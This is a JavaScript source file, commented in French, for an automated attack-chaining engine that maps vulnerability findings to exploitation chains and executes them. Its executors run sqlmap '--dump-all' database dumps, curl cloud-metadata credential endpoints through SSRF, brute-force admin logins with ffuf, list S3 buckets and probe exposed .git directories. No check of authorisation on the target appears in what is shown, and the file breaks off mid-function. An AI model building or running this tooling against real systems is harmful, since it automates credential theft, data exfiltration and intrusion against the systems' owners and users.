#!/usr/bin/env node
/**
 * Chain Builder v2 - Automatic Vulnerability Chaining Engine
 *
 * Analyse les vulnérabilités découvertes et construit automatiquement
 * des chaînes d'exploitation pour maximiser l'impact.
 *
 * Features:
 * - Relation mapping entre vulnérabilités
 * - Construction de chaînes d'exploitation
 * - Scoring de probabilité de succès
 * - Impact analysis et recommandation
 * - Parallel chain execution planning
 */

const crypto = require('crypto');
const fs = require('fs');
const path = require('path');

class ChainBuilder {
  constructor(config = {}) {
    this.config = {
      maxChainLength: config.maxChainLength || 5,
      minProbability: config.minProbability || 0.2,
      chainTimeout: config.chainTimeout || 300000,
      ...config
    };

    // Base de règles de chaînage
    this.rules = this.buildChainRules();

    // Chaînes générées
    this.generatedChains = [];
    this.executedChains = [];
    this.successfulChains = [];

    // Cache d'analyse
    this.chainCache = new Map();

    // Métriques
    this.metrics = {
      totalChainsGenerated: 0,
      totalChainsExecuted: 0,
      successfulChains: 0,
      averageChainLength: 0
    };
  }

  /**
   * Base de règles de chaînage
   * Définit comment les vulnérabilités peuvent être combinées
   */
  buildChainRules() {
    return {
      // SQL Injection Chains
      'sqli_to_rce': {
        name: 'SQLi → RCE via INTO OUTFILE',
        from: ['sqli', 'sql_injection', 'sql_injectable'],
        to: ['rce', 'shell'],
        conditions: {
          mysql: { check: ['secure_file_priv', 'file_perm'], technique: 'INTO OUTFILE' },
          mssql: { check: ['xp_cmdshell'], technique: 'xp_cmdshell' },
          postgresql: { check: ['copy_from_program'], technique: 'COPY FROM PROGRAM' }
        },
        probability: 0.6,
        impact: 'critical',
        tools: ['sqlmap']
      },

      'sqli_to_data_exfil': {
        name: 'SQLi → Database Extraction',
        from: ['sqli', 'sql_injection', 'sql_injectable'],
        to: ['data_exfil', 'credential_dump'],
        conditions: {},
        probability: 0.85,
        impact: 'critical',
        tools: ['sqlmap', 'shadowdb']
      },

      'sqli_to_auth_bypass': {
        name: 'SQLi → Authentication Bypass',
        from: ['sqli', 'sql_injection', 'sql_injectable'],
        to: ['auth_bypass'],
        conditions: { login_form: true },
        probability: 0.9,
        impact: 'high',
        tools: ['sqlmap']
      },

      // XSS Chains
      'xss_to_session_hijack': {
        name: 'XSS → Session Hijacking',
        from: ['xss', 'reflected_xss', 'stored_xss', 'blind_xss'],
        to: ['session_hijack', 'account_takeover'],
        conditions: { cookie_accessible: true, http_only_disabled: true },
        probability: 0.7,
        impact: 'high',
        tools: ['xss-hunter']
      },

      'xss_to_csrf': {
        name: 'XSS → CSRF → Account Takeover',
        from: ['xss', 'stored_xss'],
        to: ['csrf_bypass', 'account_takeover'],
        conditions: { csrf_token: 'predictable', sensitive_actions: true },
        probability: 0.6,
        impact: 'critical',
        tools: ['xss-hunter', 'custom']
      },

      'xss_to_keylogger': {
        name: 'XSS → Keylogger / Data Theft',
        from: ['stored_xss', 'persistent_xss'],
        to: ['data_theft', 'credential_capture'],
        conditions: { login_on_page: true },
        probability: 0.5,
        impact: 'high',
        tools: ['custom']
      },

      // RCE Chains
      'rce_to_persistence': {
        name: 'RCE → Persistence Establishment',
        from: ['rce', 'remote_code_execution', 'command_injection', 'shell'],
        to: ['persistence', 'backdoor'],
        conditions: { writable_dir: true, network_access: true },
        probability: 0.8,
        impact: 'critical',
        tools: ['metasploit', 'custom']
      },

      'rce_to_lateral': {
        name: 'RCE → Lateral Movement',
        from: ['rce', 'shell', 'reverse_shell', 'command_injection'],
        to: ['lateral_movement', 'pivot'],
        conditions: { internal_network: true, other_hosts: true },
        probability: 0.5,
        impact: 'critical',
        tools: ['metasploit', 'custom']
      },

      'rce_to_data_exfil': {
        name: 'RCE → Data Exfiltration',
        from: ['rce', 'shell', 'command_injection'],
        to: ['data_exfil'],
        conditions: { files_accessible: true },
        probability: 0.9,
        impact: 'critical',
        tools: ['custom']
      },

      // File Inclusion Chains
      'lfi_to_rce': {
        name: 'LFI → RCE via Log Injection',
        from: ['lfi', 'local_file_inclusion', 'path_traversal'],
        to: ['rce', 'shell'],
        conditions: { log_writable: true, php_env: true },
        probability: 0.6,
        impact: 'critical',
        tools: ['custom']
      },

      'lfi_to_data_exfil': {
        name: 'LFI → File Read → Data Exfil',
        from: ['lfi', 'local_file_inclusion', 'path_traversal'],
        to: ['data_exfil', 'credential_dump'],
        conditions: {},
        probability: 0.85,
        impact: 'high',
        tools: ['custom']
      },

      // SSRF Chains
      'ssrf_to_internal_scan': {
        name: 'SSRF → Internal Network Scan',
        from: ['ssrf', 'server_side_request_forgery'],
        to: ['internal_scan', 'port_discovery'],
        conditions: { internal_network: true },
        probability: 0.7,
        impact: 'high',
        tools: ['custom']
      },

      'ssrf_to_cloud_meta': {
        name: 'SSRF → Cloud Metadata Extraction',
        from: ['ssrf', 'server_side_request_forgery'],
        to: ['credential_dump', 'cloud_access'],
        conditions: { cloud_env: true },
        probability: 0.8,
        impact: 'critical',
        tools: ['custom']
      },

      // Authentication Chains
      'weak_cred_to_admin': {
        name: 'Weak Credentials → Admin Access',
        from: ['weak_password', 'default_credential', 'bruteforce_success'],
        to: ['admin_access', 'account_takeover'],
        conditions: { admin_interface: true },
        probability: 0.9,
        impact: 'critical',
        tools: ['hydra', 'custom']
      },

      'idor_to_data_exfil': {
        name: 'IDOR → Data Exfiltration',
        from: ['idor', 'insecure_direct_object_reference'],
        to: ['data_exfil'],
        conditions: { sequential_ids: true },
        probability: 0.75,
        impact: 'high',
        tools: ['idor-scanner', 'custom']
      },

      'deser_to_rce': {
        name: 'Deserialization → RCE',
        from: ['deserialization', 'insecure_deserialization'],
        to: ['rce', 'shell'],
        conditions: { known_gadget_chain: true },
        probability: 0.5,
        impact: 'critical',
        tools: ['metasploit', 'custom']
      },

      // Multi-hop Chains
      'sqli_to_admin_panel': {
        name: 'SQLi → Admin Creds → Admin Panel',
        from: ['sqli', 'sql_injection'],
        to: ['admin_access', 'account_takeover'],
        conditions: { users_table: true, admin_interface: true },
        probability: 0.7,
        impact: 'critical',
        tools: ['sqlmap', 'hydra']
      },

      'xss_to_rce_chain': {
        name: 'XSS → CSRF → Admin Action → RCE',
        from: ['xss', 'stored_xss'],
        to: ['rce', 'shell', 'admin_access'],
        conditions: { admin_interface: true, plugin_upload: true },
        probability: 0.4,
        impact: 'critical',
        tools: ['xss-hunter', 'custom']
      },

      'full_compromise': {
        name: 'Full Chain: Recon → Exploit → Exfil → Persist',
        from: ['rce', 'shell', 'admin_access'],
        to: ['full_compromise', 'persistence', 'data_exfil'],
        conditions: {},
        probability: 0.3,
        impact: 'critical',
        tools: ['metasploit', 'custom']
      },

      // ═══════════════════════════════════════════════════════════
      // V2 — 15 nouvelles règles avec executorType pour exécution réelle
      // ═══════════════════════════════════════════════════════════

      'sqli_to_creddump': {
        name: 'SQLi → Full Credential Dump',
        from: ['sqli', 'sql_injection', 'sql_injectable'],
        to: ['credential_dump', 'data_exfil', 'admin_creds'],
        conditions: { db_access: true, sensitive_tables: true },
        probability: 0.85, impact: 'critical',
        tools: ['sqlmap', 'shadowdb'],
        executorType: 'sqlmap_dump'
      },

      'ssrf_to_cloud_metadata': {
        name: 'SSRF → Cloud Metadata Extraction',
        from: ['ssrf', 'server_side_request_forgery'],
        to: ['cloud_keys', 'aws_tokens', 'gcp_tokens'],
        conditions: { cloud_env: true },
        probability: 0.75, impact: 'critical',
        tools: ['custom'],
        executorType: 'ssrf_metadata'
      },

      'open_bucket_to_creds': {
        name: 'Open S3 Bucket → Download All Objects',
        from: ['misconfiguration', 'open_s3', 's3_bucket'],
        to: ['data_exfil', 'aws_keys', 'db_backups'],
        conditions: { s3_listable: true },
        probability: 0.8, impact: 'critical',
        tools: ['cloud-exploiter'],
        executorType: 's3_download'
      },

      'git_exposure_to_source': {
        name: '.git Exposure → Full Source Code Dump',
        from: ['info_disclosure', 'directory_listing', 'git_exposure'],
        to: ['data_exfil', 'source_code', 'api_keys'],
        conditions: { git_dir: true },
        probability: 0.9, impact: 'high',
        tools: ['custom'],
        executorType: 'git_dump'
      },

      'graphql_introspect_to_data': {
        name: 'GraphQL Introspection → Schema Enum → Data Exfil',
        from: ['graphql_vuln', 'graphql', 'info_disclosure'],
        to: ['data_exfil', 'priv_esc'],
        conditions: { introspection_enabled: true },
        probability: 0.7, impact: 'high',
        tools: ['custom'],
        executorType: 'graphql_exploit'
      },

      'jwt_none_to_admin': {
        name: 'JWT alg:none → Admin Access',
        from: ['auth_bypass', 'jwt', 'info_disclosure'],
        to: ['admin_access', 'account_takeover'],
        conditions: { jwt_present: true },
        probability: 0.6, impact: 'critical',
        tools: ['custom'],
        executorType: 'jwt_forge'
      },

      'no_rate_limit_to_bruteforce': {
        name: 'No Rate Limit → Password Spray/Brute Force',
        from: ['weak_password', 'auth_bypass'],
        to: ['account_takeover', 'admin_access'],
        conditions: { login_endpoint: true, no_rate_limit: true },
        probability: 0.7, impact: 'high',
        tools: ['hydra', 'ffuf'],
        executorType: 'bruteforce'
      },

      'cors_misconfig_to_token': {
        name: 'CORS Misconfiguration → API Token Theft',
        from: ['misconfiguration', 'cors'],
        to: ['api_token_steal', 'data_exfil'],
        conditions: { origin_reflects: true, cors_creds: true },
        probability: 0.5, impact: 'high',
        tools: ['custom'],
        executorType: 'cors_exploit'
      },

      'ssti_to_rce': {
        name: 'SSTI → Remote Code Execution',
        from: ['ssti', 'template_injection'],
        to: ['rce', 'shell'],
        conditions: { template_engine: true },
        probability: 0.6, impact: 'critical',
        tools: ['custom'],
        executorType: 'ssti_rce'
      },

      'subdomain_takeover_to_phish': {
        name: 'Dangling CNAME → Subdomain Takeover',
        from: ['misconfiguration', 'dangling_dns'],
        to: ['phishing_page', 'cookie_steal'],
        conditions: { dangling_dns: true },
        probability: 0.8, impact: 'high',
        tools: ['custom'],
        executorType: 'subdomain_takeover'
      },

      'sqli_to_ssh_ad': {
        name: 'SQLi → SSH Pivot → Active Directory',
        from: ['sqli', 'sql_injection'],
        to: ['ad_enum', 'credential_dump', 'dcsync'],
        conditions: { db_access: true, ssh_creds_found: true },
        probability: 0.4, impact: 'critical',
        tools: ['sqlmap', 'metasploit', 'custom'],
        executorType: 'multi_hop'
      },

      'rce_to_cloud_persist': {
        name: 'RCE → Cloud Key Exfil → Cloud Persistence',
        from: ['rce', 'shell', 'command_injection'],
        to: ['cloud_persistence', 'data_exfil'],
        conditions: { command_exec: true, cloud_metadata: true },
        probability: 0.5, impact: 'critical',
        tools: ['custom'],
        executorType: 'cloud_persist'
      },

      'deser_to_rce_exec': {
        name: 'Java Deserialization → RCE (ysoserial)',
        from: ['deserialization', 'insecure_deserialization'],
        to: ['rce', 'shell'],
        conditions: { known_gadget_chain: true, ysoserial_chain: true },
        probability: 0.5, impact: 'critical',
        tools: ['metasploit', 'custom'],
        executorType: 'deser_rce'
      },

      'exposed_panel_to_admin': {
        name: 'Exposed Admin Panel → Default Creds → Admin Access',
        from: ['misconfiguration', 'info_disclosure'],
        to: ['admin_access', 'account_takeover'],
        conditions: { admin_interface: true },
        probability: 0.7, impact: 'critical',
        tools: ['hydra', 'nuclei'],
        executorType: 'default_creds'
      }
    };
  }

  /**
   * Point d'entrée: analyse des trouvailles et construction de chaînes
   */
  analyze(findings, targetProfile = null) {
    const chains = [];
    const vulnerabilities = this.categorizeFindings(findings);
    const targetTech = targetProfile?.technologies || {};

    // Construire toutes les chaînes possibles
    for (const [ruleId, rule] of Object.entries(this.rules)) {
      // Vérifier si les prérequis sont remplis
      const matchingVulns = this.findMatchingVulnerabilities(vulnerabilities, rule.from);
      if (matchingVulns.length === 0) continue;

      // Vérifier les conditions de la règle
      if (!this.checkConditions(rule.conditions, targetTech, matchingVulns)) continue;

      // Créer la chaîne
      const chain = this.buildChain(ruleId, rule, matchingVulns, targetTech);
      if (chain && chain.probability >= this.config.minProbability) {
        chains.push(chain);
      }
    }

    // Construire des chaînes multi-étapes
    const multiChains = this.buildMultiStepChains(chains, vulnerabilities, targetTech);

    // Trier par impact et probabilité
    const allChains = [...chains, ...multiChains]
      .sort((a, b) => {
        const scoreA = this.scoreChain(a);
        const scoreB = this.scoreChain(b);
        return scoreB - scoreA;
      });

    // Stocker
    this.generatedChains = allChains;
    this.metrics.totalChainsGenerated += allChains.length;
    this.metrics.averageChainLength = allChains.reduce((sum, c) => sum + c.steps.length, 0) / Math.max(allChains.length, 1);

    return {
      chains: allChains,
      recommendedChain: allChains[0] || null,
      totalChains: allChains.length,
      analysis: {
        highestImpact: allChains[0]?.impact || 'none',
        averageProbability: allChains.reduce((s, c) => s + c.probability, 0) / Math.max(allChains.length, 1),
        coverageScore: allChains.length / Object.keys(this.rules).length
      }
    };
  }

  /**
   * Catégorisation des trouvailles par type
   */
  categorizeFindings(findings) {
    const categories = {
      sqli: [], xss: [], rce: [], lfi: [], ssrf: [],
      idor: [], deserialization: [], weak_password: [], misconfiguration: [],
      info_disclosure: [], csrf: [], command_injection: [],
      auth_bypass: [], privilege_escalation: [], directory_listing: [],
      file_upload: [], open_redirect: [], xxe: [], template_injection: [],
      ssti: [], nosqli: [], ldap_injection: [], header_injection: [],
      smuggling: [], websocket_vuln: [], graphql_vuln: [],
      other: []
    };

    const typePatterns = {
      sqli: ['sqli', 'sql injection', 'sql_injectable', 'parameter is vulnerable'],
      xss: ['xss', 'cross-site scripting', 'cross site scripting'],
      rce: ['rce', 'remote code execution', 'remote_code_execution', 'shell'],
      lfi: ['lfi', 'local file inclusion', 'path traversal', 'path_traversal'],
      ssrf: ['ssrf', 'server side request forgery', 'server_side_request_forgery'],
      idor: ['idor', 'insecure direct object reference', 'insecure_direct_object_reference'],
      deserialization: ['deserialization', 'insecure deserialization'],
      weak_password: ['weak password', 'weak_password', 'default password', 'bruteforce', 'brute force'],
      command_injection: ['command injection', 'command_injection', 'os command'],
      csrf: ['csrf', 'cross-site request forgery', 'cross_site_request_forgery'],
      auth_bypass: ['auth bypass', 'authentication bypass', 'auth_bypass'],
      file_upload: ['file upload', 'file_upload', 'arbitrary file upload'],
      open_redirect: ['open redirect', 'open_redirect'],
      ssti: ['ssti', 'server side template injection', 'template injection'],
      nosqli: ['nosqli', 'nosql injection', 'mongodb injection'],
      graphql_vuln: ['graphql', 'graphql introspection'],
    };

    for (const finding of findings) {
      const text = `${finding.title || ''} ${finding.detail || ''} ${finding.tool || ''} ${finding.evidence || ''}`.toLowerCase();
      let categorized = false;

      for (const [category, patterns] of Object.entries(typePatterns)) {
        if (patterns.some(p => text.includes(p))) {
          categories[category].push(finding);
          categorized = true;
        }
      }

      if (!categorized) {
        categories.other.push(finding);
      }
    }

    return categories;
  }

  /**
   * Trouve les vulnérabilités correspondant aux prérequis d'une règle
   */
  findMatchingVulnerabilities(vulnerabilities, requiredTypes) {
    const matches = [];
    for (const reqType of requiredTypes) {
      for (const [cat, findings] of Object.entries(vulnerabilities)) {
        if (cat === reqType && findings.length > 0) {
          matches.push(...findings);
        }
      }
    }
    return matches;
  }

  /**
   * Vérification des conditions d'une règle
   */
  checkConditions(conditions, targetTech, matchingVulns) {
    if (!conditions || Object.keys(conditions).length === 0) return true;

    for (const [key, value] of Object.entries(conditions)) {
      switch (key) {
        case 'mysql':
          if (value.technique && !targetTech.database?.some(d => d.name.toLowerCase().includes('mysql'))) return false;
          break;
        case 'mssql':
          if (!targetTech.database?.some(d => d.name.toLowerCase().includes('mssql'))) return false;
          break;
        case 'php_env':
          if (!targetTech.tech?.some(t => t.name.toLowerCase().includes('php'))) return false;
          break;
        case 'cloud_env':
          if (!targetTech.cloud?.some(c => ['AWS', 'GCP', 'Azure'].includes(c.name))) return false;
          break;
        case 'admin_interface':
          // Toujours supposer admin interface comme probable
          break;
        case 'login_form':
          // Supposer plausible
          break;
        default:
          // Conditions non vérifiables = supposées vraies
          break;
      }
    }

    return true;
  }

  /**
   * Construction d'une chaîne d'exploitation
   */
  buildChain(ruleId, rule, vulns, targetTech) {
    const steps = [];

    // Step 1: Exploitation des vulnérabilités sources
    let techDetails = '';
    for (const vuln of vulns) {
      steps.push({
        order: steps.length + 1,
        action: `Exploit ${vuln.tool || 'detected'} vulnerability`,
        findingId: vuln.id,
        evidence: (vuln.evidence || vuln.detail || '').slice(0, 100),
        tool: vuln.tool || rule.tools[0]
      });
      techDetails += `${vuln.tool || 'unknown'}: ${(vuln.detail || vuln.evidence || '').slice(0, 100)}\n`;
    }

    // Step 2: Goal
    steps.push({
      order: steps.length + 1,
      action: rule.name,
      goal: rule.to[0],
      tools: rule.tools
    });

    // Calcul de probabilité ajustée
    let probability = rule.probability;
    // Bonus pour les conditions favorables
    const conditionsMet = Object.keys(rule.conditions).length;
    probability += conditionsMet * 0.05;
    // Bonus pour les multiples vulnérabilités sources
    probability += Math.min(vulns.length * 0.05, 0.15);
    // Ajustement par la tech stack
    if (targetTech.framework?.length > 0) probability += 0.05;

    const chain = {
      id: `CHAIN_${crypto.randomBytes(4).toString('hex').toUpperCase()}`,
      ruleId,
      name: rule.name,
      steps,
      from: rule.from,
      to: rule.to,
      tools: [...new Set(rule.tools)],
      probability: Math.min(probability, 0.99),
      impact: rule.impact,
      difficulty: this.calculateDifficulty(probability),
      estimatedTime: this.estimateTime(steps.length, rule.to),
      targetTech: targetTech ? Object.keys(targetTech).filter(k => targetTech[k]?.length > 0).length > 0 : false,
      createdAt: Date.now()
    };

    return chain;
  }

  /**
   * Calculate difficulty level
   */
  calculateDifficulty(probability) {
    if (probability >= 0.8) return 'easy';
    if (probability >= 0.5) return 'medium';
    if (probability >= 0.3) return 'hard';
    return 'expert';
  }

  /**
   * Estimation du temps nécessaire
   */
  estimateTime(numSteps, goals) {
    const baseTime = numSteps * 30000; // 30s per step
    const goalMultiplier = goals.includes('full_compromise') ? 5 :
                           goals.includes('rce') ? 3 :
                           goals.includes('shell') ? 3 : 1;
    return baseTime * goalMultiplier;
  }

  /**
   * Construction de chaînes multi-étapes
   */
  buildMultiStepChains(existingChains, vulnerabilities, targetTech) {
    const multiChains = [];
    const chainableVulns = ['sqli', 'xss', 'rce', 'lfi', 'ssrf', 'weak_password'];

    // Chercher des patterns de chaînage longs
    for (const startType of chainableVulns) {
      for (const endType of chainableVulns) {
        if (startType === endType) continue;

        const startVulns = vulnerabilities[startType];
        const endVulns = vulnerabilities[endType];
        if (!startVulns?.length || !endVulns?.length) continue;

        // Construire une chaîne multi-hop si possible
        const existingChain = existingChains.find(c =>
          c.from.includes(startType) && c.to.includes(endType)
        );
        if (!existingChain) continue;

        // Chaîne: startType -> endType
        let intermediateType = null;
        // Trouver un intermédiaire
        const possibleIntermediates = chainableVulns.filter(t =>
          t !== startType && t !== endType && vulnerabilities[t]?.length > 0
        );

        if (possibleIntermediates.length > 0) {
          intermediateType = possibleIntermediates[0];
        }

        const steps = [];
        steps.push({
          order: 1,
          action: `Exploit ${startType}`,
          findingId: startVulns[0].id,
          tool: startVulns[0].tool || 'custom'
        });

        if (intermediateType) {
          steps.push({
            order: 2,
            action: `Pivot via ${intermediateType}`,
            findingId: vulnerabilities[intermediateType][0].id,
            tool: vulnerabilities[intermediateType][0].tool || 'custom'
          });
        }

        steps.push({
          order: steps.length + 1,
          action: `Achieve ${endType} exploitation`,
          tool: endVulns[0].tool || 'custom'
        });

        const probability = 0.3 + (Object.keys(targetTech).length * 0.02);
        multiChains.push({
          id: `MULTI_CHAIN_${crypto.randomBytes(4).toString('hex').toUpperCase()}`,
          name: `Multi-hop: ${startType.toUpperCase()} → ${intermediateType ? intermediateType.toUpperCase() + ' → ' : ''}${endType.toUpperCase()}`,
          steps,
          from: [startType],
          to: [endType],
          tools: [...new Set([startVulns[0].tool, endVulns[0].tool].filter(Boolean))],
          probability: Math.min(probability, 0.8),
          impact: 'critical',
          difficulty: 'hard',
          estimatedTime: (steps.length + 1) * 45000,
          isMultiHop: true,
          createdAt: Date.now()
        });
      }
    }

    return multiChains;
  }

  /**
   * Scoring d'une chaîne
   */
  scoreChain(chain) {
    const impactScores = { critical: 100, high: 75, medium: 50, low: 25 };
    const impactScore = impactScores[chain.impact] || 50;
    const probScore = chain.probability * 100;
    const lengthBonus = Math.min(chain.steps.length * 5, 20); // Longer chains = more impact
    const multiHopBonus = chain.isMultiHop ? 15 : 0;

    return impactScore * 0.4 + probScore * 0.35 + lengthBonus + multiHopBonus;
  }

  /**
   * Exécution simulée d'une chaîne (pour planification)
   */
  async simulateChain(chain) {
    const maxTime = chain.estimatedTime;
    const successProbability = chain.probability;
    const random = Math.random();
    const simulatedSuccess = random < successProbability;

    return {
      chainId: chain.id,
      chainName: chain.name,
      simulatedSuccess,
      simulatedTime: Math.floor(maxTime * (0.5 + Math.random() * 0.5)),
      steps: chain.steps.map(s => ({
        ...s,
        simulated: true,
        likelyOutcome: simulatedSuccess ? 'success' : 'failure'
      })),
      confidence: successProbability,
      recommendation: simulatedSuccess ? 'execute' : 'try_alternative'
    };
  }

  /**
   * Enregistre le résultat d'exécution d'une chaîne
   */
  recordExecution(chainId, success, details = {}) {
    const chain = this.generatedChains.find(c => c.id === chainId);
    if (!chain) return null;

    this.metrics.totalChainsExecuted++;
    if (success) this.metrics.successfulChains++;

    const record = {
      chainId,
      chainName: chain.name,
      success,
      executedAt: Date.now(),
      executionTime: details.executionTime,
      findings: details.findings || [],
      toolsUsed: chain.tools
    };

    this.executedChains.push(record);
    if (success) this.successfulChains.push(record);

    // Apprentissage: ajuster la probabilité de cette chaîne
    const adjustment = success ? 0.05 : -0.05;
    chain.probability = Math.max(0.1, Math.min(0.99, chain.probability + adjustment));

    return record;
  }

  /**
   * Obtient les chaînes recommandées pour exécution
   */
  getRecommendedChains(maxResults = 5) {
    // Priorité aux chaînes non exécutées avec le meilleur score
    const executedIds = new Set(this.executedChains.map(c => c.chainId));
    const available = this.generatedChains
      .filter(c => !executedIds.has(c.id))
      .sort((a, b) => this.scoreChain(b) - this.scoreChain(a));

    return available.slice(0, maxResults);
  }

  /**
   * Obtient les prochaines actions immédiates basées sur les chaînes
   */
  getNextActions() {
    const top = this.getRecommendedChains(3);
    if (top.length === 0) return [];

    return top.map(chain => ({
      chainId: chain.id,
      chainName: chain.name,
      immediateAction: chain.steps[0].action,
      tool: chain.steps[0].tool,
      priority: this.scoreChain(chain),
      estimatedTime: chain.estimatedTime
    }));
  }

  // ══════════════════════════════════════════════════════════
  // V2 — Chain Execution Engine
  // ══════════════════════════════════════════════════════════

  /**
   * Exécute une chaîne d'attaque avec les outils réels
   * @param {string} chainId - ID de la chaîne à exécuter
   * @param {object} context - { findings, workDir, targetProfile, spawnCmd }
   * @returns {object} { success, output, newFindings, duration }
   */
  async executeChain(chainId, context) {
    const chain = this.generatedChains.find(c => c.id === chainId);
    if (!chain) return { success: false, error: `Chain ${chainId} not found` };

    // Valider probabilité minimale
    if (chain.probability < this.config.minProbability) {
      return { success: false, error: 'Probability below threshold', chain };
    }

    const probeOnly = chain.probability < 0.3;
    const executor = this._getExecutor(chain, context);
    if (!executor) {
      return { success: false, error: `No executor for chain ${chain.ruleId}`, probeOnly: true };
    }

    const startTime = Date.now();
    let result;
    try {
      const timeoutMs = Math.min(chain.estimatedTime || 120000, 120000);
      result = await this._runWithTimeout(executor, timeoutMs);
    } catch (e) {
      result = { success: false, error: e.message };
    }

    // Enregistrer le résultat
    this.recordExecution(chainId, result.success, {
      executionTime: Date.now() - startTime,
      findings: result.newFindings || []
    });

    // Proposer la chaîne suivante si succès
    let nextChain = null;
    if (result.success && result.newFindings && result.newFindings.length > 0) {
      const nextAnalysis = this.analyze(
        [...(context.findings || []), ...result.newFindings],
        context.targetProfile || null
      );
      nextChain = nextAnalysis.recommendedChain ? nextAnalysis.recommendedChain.id : null;
    }

    return {
      success: result.success,
      chain,
      output: result.output || '',
      newFindings: result.newFindings || [],
      nextChain,
      duration: Date.now() - startTime,
      probeOnly
    };
  }

  /**
   * Sélectionne l'exécuteur approprié pour une règle
   */
  _getExecutor(chain, context) {
    const { spawnCmd, workDir } = context;
    const executorType = chain.executorType || 'custom';

    const executors = {
      // sqlmap --dump-all sur l'URL vulnerable
      'sqlmap_dump': async () => {
        const targets = (context.findings || []).filter(f =>
          f.type === 'sqli' || f.type === 'sql_injection'
        ).slice(0, 3);
        let output = '';
        for (const t of targets) {
          const url = t.endpoint || t.url || '';
          if (url && spawnCmd) {
            const dumpDir = path.join(workDir || '/tmp', 'chains', 'sqlmap');
            try { fs.mkdirSync(dumpDir, { recursive: true }); } catch {}
            const r = await spawnCmd(
              `sqlmap -u "${url}" --batch --dump-all --random-agent --time-sec 3 --output-dir="${dumpDir}" 2>/dev/null | tail -20`,
              120
            );
            output += r.stdout || '';
          }
        }
        return {
          success: output.length > 10,
          output: output.slice(0, 1000),
          newFindings: output.length > 10 ? [{
            id: `CHAIN_${Date.now()}`,
            type: 'credential_dump',
            severity: 'critical',
            tool: 'chain-builder',
            chainId: chain.id,
            detail: 'SQLi credential dump executed'
          }] : []
        };
      },

      // SSRF → Cloud metadata endpoints
      'ssrf_metadata': async () => {
        const metadataUrls = [
          'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
          'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/',
          'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
        ];
        let output = '';
        for (const url of metadataUrls) {
          if (spawnCmd) {
            const r = await spawnCmd(`curl -sf --max-time 5 "${url}" 2>/dev/null || true`, 10);
            if (r.stdout && !r.stdout.includes('404') && r.stdout.length > 5) {
              output += `[${url}]: ${r.stdout.slice(0, 500)}\n`;
            }
          }
        }
        return {
          success: output.length > 0,
          output: output.slice(0, 2000),
          newFindings: output.length > 0 ? [{
            id: `CHAIN_${Date.now()}`,
            type: 'cloud_metadata',
            severity: 'critical',
            tool: 'chain-builder',
            chainId: chain.id,
            evidence: output.slice(0, 200)
          }] : []
        };
      },

      // Git dumper
      'git_dump': async () => {
        const baseUrls = [...new Set((context.findings || [])
          .filter(f => f.type === 'info_disclosure' || (f.endpoint || '').includes('.git'))
          .map(f => f.endpoint || f.url || '')
          .filter(Boolean))];
        let found = false;
        for (const base of baseUrls) {
          const gitUrl = base.endsWith('.git') ? base : `${base.replace(/\/+$/, '')}/.git/`;
          if (spawnCmd) {
            const r = await spawnCmd(`curl -sf --max-time 5 "${gitUrl}HEAD" 2>/dev/null || true`, 10);
            if (r.stdout && r.stdout.startsWith('ref:')) {
              found = true;
            }
          }
        }
        return { success: found, output: found ? 'Git repository confirmed accessible' : 'No git access' };
      },

      // JWT forge (alg:none)
      'jwt_forge': async () => {
        let output = '';
        const findings = context.findings || [];
        for (const f of findings) {
          if (f.type === 'jwt' && f.evidence) {
            const parts = f.evidence.split('.');
            if (parts.length === 3) {
              try {
                const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString());
                if (header.alg === 'none' || header.alg === 'None' || !header.alg) {
                  output += `JWT alg:none detected in ${f.evidence.slice(0, 40)}...\n`;
                }
              } catch {}
            }
          }
        }
        return {
          success: output.length > 0,
          output,
          newFindings: output.length > 0 ? [{
            id: `CHAIN_${Date.now()}`,
            type: 'auth_bypass',
            severity: 'critical',
            tool: 'chain-builder',
            chainId: chain.id,
            detail: 'JWT alg:none vulnerability confirmed — forgery possible'
          }] : []
        };
      },

      // Brute force sur login endpoint
      'bruteforce': async () => {
        let output = '';
        const findings = context.findings || [];
        for (const f of findings) {
          if (f.type === 'weak_password' && f.endpoint && spawnCmd) {
            const url = f.endpoint;
            const r = await spawnCmd(
              `ffuf -w /home/mass/pentest/wordlists/permutations.txt:pass -u "${url}" -X POST -d "username=admin&password=pass" -fc 401,403 -t 50 -s 2>/dev/null | head -5`,
              30
            );
            if (r.stdout && r.stdout.trim()) {
              output += `Potential creds found: ${r.stdout.trim()}\n`;
            }
          }
        }
        return {
          success: output.length > 0,
          output: output.slice(0, 1000)
        };
      },

      // S3 bucket download probe
      's3_download': async () => {
        let output = '';
        const findings = context.findings || [];
        for (const f of findings) {
          const bucket = f.bucket || (f.evidence || '').match(/s3:\/\/([^\/\s]+)/)?.[1];
          if (bucket && spawnCmd) {
            const r = await spawnCmd(
              `aws s3 ls s3://${bucket}/ --max-items 20 2>/dev/null || echo "ACCESS_DENIED"`,
              15
            );
            if (r.stdout && !r.stdout.includes('ACCESS_DENIED')) {
              output += `S3 bucket ${bucket} is listable!\n${r.stdout.slice(0, 500)}\n`;
            }
          }
        }
        return {
          success: output.length > 0,
          output: output.slice(0, 2000),
          newFindings: output.length > 0 ? [{
            id: `CHAIN_${Date.now()}`,
            type: 'open_s3',
            severity: 'critical',
            tool: 'chain-builder',
            chainId: chain.id,
            detail: 'S3 bucket confirmed accessible'
          }] : []
        };
      },

      // Exécuteur par défaut
      'custom': async () => {
        return { success: false, output: 'Custom executor — analysis only', probeOnly: true };
      },

      // Placeholders pour les exécuteurs non implémentés
      'graphql_exploit': async () => ({ success: false, output: 'GraphQL executor placeholder', probeOnly: true }),
      'ssti_rce': async () => ({ success: false, output: 'SSTI executor placeholder', probeOnly: true }),
      'cors_exploit': async () => ({ success: false, output: 'CORS executor placeholder', probeOnly: true }),
      'subdomain_takeover': async () => ({ success: false, output: 'Takeover executor placeholder', probeOnly: true }),
      'multi_hop': async () => ({ success: false, output: 'Multi-hop executor placeholder', probeOnly: true }),
      'cloud_persist': async () => ({ success: false, output: 'Cloud persist executor placeholder', probeOnly: true }),
      'deser_rce': async () => ({ success: false, output: 'Deserialization executor placeholder', probeOnly: true }),
      'default_creds': async () => ({ success: false, output: 'Default creds executor placeholder', probeOnly: true })
    };

    return executors[executorType] || executors.custom;
  }

  /**
   * Exécute une fonction avec timeout
   */
  async _runWithTimeout(executorFn, timeoutMs) {
    return new Promise((resolve) => {
      const timer = setTimeout(() => {
        resolve({ success: false, error: 'timeout', output: '' });
      }, timeoutMs);

      executorFn().then(result => {
        clearTimeout(timer);
        resolve(result);
